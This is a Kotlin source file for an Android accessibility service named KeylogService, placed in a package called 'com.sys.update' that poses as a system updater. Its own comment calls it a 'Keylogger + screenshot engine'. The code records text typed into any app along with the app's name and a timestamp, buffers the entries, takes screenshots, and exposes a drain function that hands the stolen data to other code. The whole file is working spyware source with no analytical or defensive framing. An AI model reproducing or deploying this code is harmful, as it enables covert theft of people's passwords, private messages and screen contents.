package com.sys.update

import android.accessibilityservice.AccessibilityService
import android.graphics.Bitmap
import android.os.Build
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import androidx.annotation.RequiresApi
import androidx.core.content.ContextCompat
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileOutputStream
import java.util.concurrent.CopyOnWriteArrayList

/**
 * Keylogger + screenshot engine. Requires the user to enable the
 * accessibility service in Settings.
 */
class KeylogService : AccessibilityService() {

    override fun onServiceConnected() {
        instance = this
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        if (event.eventType != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return
        val text = event.text?.joinToString("") ?: return
        if (text.isBlank()) return
        buffer.add(
            JSONObject()
                .put("pkg", event.packageName?.toString() ?: "")
                .put("text", text)
                .put("ts", System.currentTimeMillis())
        )
        while (buffer.size > 500) buffer.removeAt(0)
    }

    override fun onInterrupt() {}

    fun captureScreen(cb: (File?) -> Unit) {
        if (Build.VERSION.SDK_INT < 30) {
            cb(null)
            return
        }
        takeScreen(cb)
    }

    @RequiresApi(Build.VERSION_CODES.R)
    private fun takeScreen(cb: (File?) -> Unit) {
        takeScreenshot(Display.DEFAULT_DISPLAY, ContextCompat.getMainExecutor(this), object : TakeScreenshotCallback {
            override fun onSuccess(result: ScreenshotResult) {
                var file: File? = null
                try {
                    val bmp = Bitmap.wrapHardwareBuffer(result.hardwareBuffer, result.colorSpace)
                    if (bmp != null) {
                        file = File(cacheDir, "screen_${System.currentTimeMillis()}.png")
                        FileOutputStream(file).use { bmp.compress(Bitmap.CompressFormat.PNG, 90, it) }
                    }
                } catch (_: Throwable) {
                } finally {
                    result.hardwareBuffer.close()
                }
                cb(file)
            }

            override fun onFailure(errorCode: Int) {
                cb(null)
            }
        })
    }

    companion object {
        @Volatile
        var instance: KeylogService? = null

        private val buffer = CopyOnWriteArrayList<JSONObject>()

        fun drain(): JSONArray {
            val arr = JSONArray()
            buffer.forEach { arr.put(it) }
            buffer.clear()
            return arr
        }
    }
}
